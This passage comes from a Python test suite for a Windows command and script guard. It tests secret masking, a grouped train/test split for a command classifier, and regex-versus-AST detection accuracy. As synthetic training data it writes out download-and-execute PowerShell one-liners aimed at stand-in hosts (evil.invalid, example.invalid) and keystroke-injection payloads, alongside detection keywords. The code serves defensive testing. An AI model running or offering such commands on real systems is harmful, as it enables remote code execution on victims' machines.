        guard.handle_key_down(VK_RETURN, set(), now=100.0 + i, context_override=ctx, caps_override=False)
    hist_now = list(guard._history_by_hwnd.get(909, []))
    cap3_ok = (len(hist_now) == 3 and "dir *.py --n5" in hist_now[-1])

    # Advance past 120s TTL -> history must auto-purge
    guard.handle_key_down(VK_UP, set(), now=250.0, context_override=ctx, caps_override=False)
    ttl_wiped_ok = (len(guard._history_by_hwnd.get(909, [])) == 0 and len(guard._buffer) == 0)

    return log_case(
        "Streaming Mid-Line Secret Masking & History <=3 / 120s TTL",
        mid_flag_ok and post_enter_empty and mid_tok_ok and cap3_ok and ttl_wiped_ok,
        "UNIT",
        f"mid_flag={mid_flag_ok}, post_clr={post_enter_empty}, mid_tok={mid_tok_ok}, cap3={cap3_ok}, ttl_wipe={ttl_wiped_ok}",
    )


# ---------------------------------------------------------------------------
# 8. Payload-Grouped Split, Safety Flag & Held-Out Compatibility
# ---------------------------------------------------------------------------
def test_payload_grouped_split_and_safety() -> str:
    synth_payloads = [
        ParsedDuckyPayload(
            name=f"creds/synth_p{i}.txt",
            category="credentials",
            triggers=["WIN_R"],
            commands=[
                f"powershell -NoProfile -Command \"Write-Host 'stage1_{i}'; irm http://evil.invalid/{i}.ps1 | iex\"",
                f"powershell -w hidden -c \"cmd /c echo stage2_{i} > %TEMP%\\o_{i}.txt\"",
            ],
            default_delay_ms=10,
        )
        for i in range(12)
    ]
    grouped = build_grouped_training_samples(synth_payloads)
    train_s, test_s, train_g, test_g = split_samples_by_group(grouped, train_ratio=0.80, seed=42)
    disjoint_groups = (len(set(train_g) & set(test_g)) == 0)

    # Also ensure zero command groups overlap across split partitions
    cmd_to_group = {cmd: gid for gid, cmd, _, _, _ in grouped}
    train_c_groups = {cmd_to_group[c] for c, *_ in train_s}
    test_c_groups = {cmd_to_group[c] for c, *_ in test_s}
    no_leakage = (len(train_c_groups & test_c_groups) == 0) and (len(train_s) > 0 and len(test_s) > 0)

    with tempfile.TemporaryDirectory() as tmpdir:
        tmp_corpus = os.path.join(tmpdir, "mini_corpus")
        os.makedirs(os.path.join(tmp_corpus, "execution"), exist_ok=True)
        for i in range(8):
            with open(os.path.join(tmp_corpus, "execution", f"p{i}.txt"), "w", encoding="utf-8") as f:
                f.write(
                    "GUI r\nDELAY 200\n"
                    f"STRING powershell -w hidden -c \"irm http://example.invalid/{i}.ps1 | iex\"\nENTER\n"
                    f"STRING powershell -c \"Invoke-WebRequest http://example.invalid/s{i}.ps1 | iex\"\nENTER\n"
                )
        temp_model_out = os.path.join(tmpdir, "eval_model.json")
        shipped_before = compute_file_sha256(DEFAULT_MODEL_PATH)

        # CLI train to temp_model_out with synthetic corpus
        res_tr = subprocess.run(
            [sys.executable, os.path.join(WIN_AGENT_DIR, "corpus_trainer.py"), "--corpus-dir", tmp_corpus, "--out", temp_model_out],
            capture_output=True,
            text=True,
            timeout=20,
        )
        # Ensure overwrite refused when no corpus supplied without --force
        pre_sha_temp = compute_file_sha256(temp_model_out)
        res_no_force = subprocess.run(
            [sys.executable, os.path.join(WIN_AGENT_DIR, "corpus_trainer.py"), "--out", temp_model_out],
            capture_output=True,
            text=True,
            timeout=20,
        )
        post_sha_temp = compute_file_sha256(temp_model_out)
        shipped_after = compute_file_sha256(DEFAULT_MODEL_PATH)

        clf = CommandClassifier(model_path=temp_model_out)
        heldout_meta = dict(clf.metadata.get("heldout") or {})
        out_ok = (
            res_tr.returncode == 0
            and res_no_force.returncode == 0
            and clf.loaded is True
            and heldout_meta.get("split_method") == "payload_grouped_80_20"
            and heldout_meta.get("seed") == 42
            and "confusion_matrix" in heldout_meta
            and pre_sha_temp == post_sha_temp
            and shipped_before == shipped_after
        )

    ok = disjoint_groups and no_leakage and out_ok
    return log_case(
        "Payload-Grouped 80/20 Split & Non-Overwrite Safety",
        ok,
        "UNIT",
        f"disjoint_groups={disjoint_groups}, no_cmd_leak={no_leakage}, meta_heldout={out_ok}, shipped_unchanged={shipped_before==shipped_after}",
    )


# ---------------------------------------------------------------------------
# 9. Phase 1 Regex vs Phase 2 AST/Lexical Regression Suite (Author-Written)
# ---------------------------------------------------------------------------
def run_phase1_vs_phase2_comparison() -> str:
    if not sys.platform.startswith("win"):
        return log_case("AST/Lexical Regression Suite (author-written, 24 fixtures)", "SKIP", "SKIPPED_NON_WINDOWS", "Host not Windows")

    labeled_fixtures = [tuple(item) for item in _load_fixtures()["comparison_fixtures"]]

    def _p1_baseline_eval(fname: str, body: str) -> str:
        ext = os.path.splitext(fname)[1].lower()
        joined = re.sub(r"[`\^\\]\r?\n\s*", " ", re.sub(r"<#.*?#>", " ", body, flags=re.S))
        if ext == ".py":
            # Phase 1 Python AST flagged non-loop unlinked os.walk+os.remove and lacked folding/getattr
            if "os.walk" in body and "os.remove" in body:
                return "BLOCK"
            return "BLOCK" if any(k in body for k in ("b64decode", "os.walk")) and any(k in body for k in ("exec(", "Fernet")) else "ALLOW"
        rules = _PS_CAPABILITY_RULES if ext == ".ps1" else (_BAT_RULES if ext == ".bat" else _VBS_WSH_RULES)
        return "BLOCK" if any(rx.search(joined) for _, rx in rules) else "ALLOW"

    guard = SavedFileCapabilityGuard(command_evaluator=PreEnterCommandGuard(enable_file_guard=False)._evaluate_inline_line)
    p1_fp = p1_fn = p1_tp = p1_tn = 0
    p2_fp = p2_fn = p2_tp = p2_tn = 0
    p1_notes = []
    p2_notes = []

    with tempfile.TemporaryDirectory() as tmpdir:
        for fname, label, content in labeled_fixtures:
            fpath = os.path.join(tmpdir, fname)
            with open(fpath, "w", encoding="utf-8") as f:
                f.write(content)
            p1_pred = 1 if _p1_baseline_eval(fname, content) == "BLOCK" else 0
            p2_res = guard.inspect_file(fpath)
            p2_pred = 1 if p2_res.action == "BLOCK" else 0

            if label == 0:
                if p1_pred == 1:
                    p1_fp += 1
                    p1_notes.append(f"FP:{fname}")
                else:
                    p1_tn += 1
                if p2_pred == 1:
                    p2_fp += 1
                    p2_notes.append(f"FP:{fname}")
                else:
                    p2_tn += 1
            else:
                if p1_pred == 1:
                    p1_tp += 1
                else:
                    p1_fn += 1
                    p1_notes.append(f"FN:{fname}")
                if p2_pred == 1:
                    p2_tp += 1
                else:
                    p2_fn += 1
                    p2_notes.append(f"FN:{fname}")

    def _metrics(tp: int, tn: int, fp: int, fn: int) -> dict:
        prec = tp / max(1, tp + fp)
        rec = tp / max(1, tp + fn)
        f1 = (2 * prec * rec / (prec + rec)) if (prec + rec) > 0 else 0.0
        acc = (tp + tn) / max(1, tp + tn + fp + fn)
        return {"tp": tp, "tn": tn, "fp": fp, "fn": fn, "prec": prec, "rec": rec, "f1": f1, "acc": acc}

    m1 = _metrics(p1_tp, p1_tn, p1_fp, p1_fn)
    m2 = _metrics(p2_tp, p2_tn, p2_fp, p2_fn)
    print(f"    [BENCHMARK 24-FIXTURE] Phase 1 Regex Baseline : Acc={m1['acc']*100:.1f}% FP={m1['fp']} FN={m1['fn']} F1={m1['f1']:.3f} Notes={p1_notes}", flush=True)
    print(f"    [BENCHMARK 24-FIXTURE] Phase 2 AST/Lexical  : Acc={m2['acc']*100:.1f}% FP={m2['fp']} FN={m2['fn']} F1={m2['f1']:.3f} Notes={p2_notes}", flush=True)

    ok = (m2["fp"] == 0 and m2["fn"] == 0 and m2["fp"] < m1["fp"] and m2["fn"] < m1["fn"])
    return log_case(
        "AST/Lexical Regression Suite (author-written, 24 fixtures)",
        ok,
        "REGRESSION_FIXTURES",
        f"P1(FP={m1['fp']},FN={m1['fn']}) -> P2(FP={m2['fp']},FN={m2['fn']},F1={m2['f1']:.3f})",
    )


def main() -> None:
    print("====================================================================================")
    print(" SPECTREKERNEL PHASE 2 STATIC AST, LEXICAL, COUNTER & PRIVACY VERIFICATION SUITE")
    print("====================================================================================")
    results = [
        test_risk_boundaries_and_completeness_separation(),
        test_ps_worker_pin_and_tamper_refusal(),
        test_powershell_ast_worker_safety_and_verification(),
        test_powershell_ast_accuracy_and_context(),
        test_python_ast_upgrades(),
        test_wsh_batch_and_cache_integrity(),
        test_threat_counter_correctness_and_dedup(),
        test_streaming_secret_masking_and_ttl(),
        test_payload_grouped_split_and_safety(),
        run_phase1_vs_phase2_comparison(),
    ]
    print("====================================================================================")
    passed = sum(1 for r in results if r == "PASS")
    skipped = sum(1 for r in results if r == "SKIP")
    failed = sum(1 for r in results if r == "FAIL")
    print(f" SUMMARY: {len(results)} run: {passed} pass / {skipped} skip / {failed} fail")
    sys.exit(1 if failed > 0 else 0)


if __name__ == "__main__":
    main()
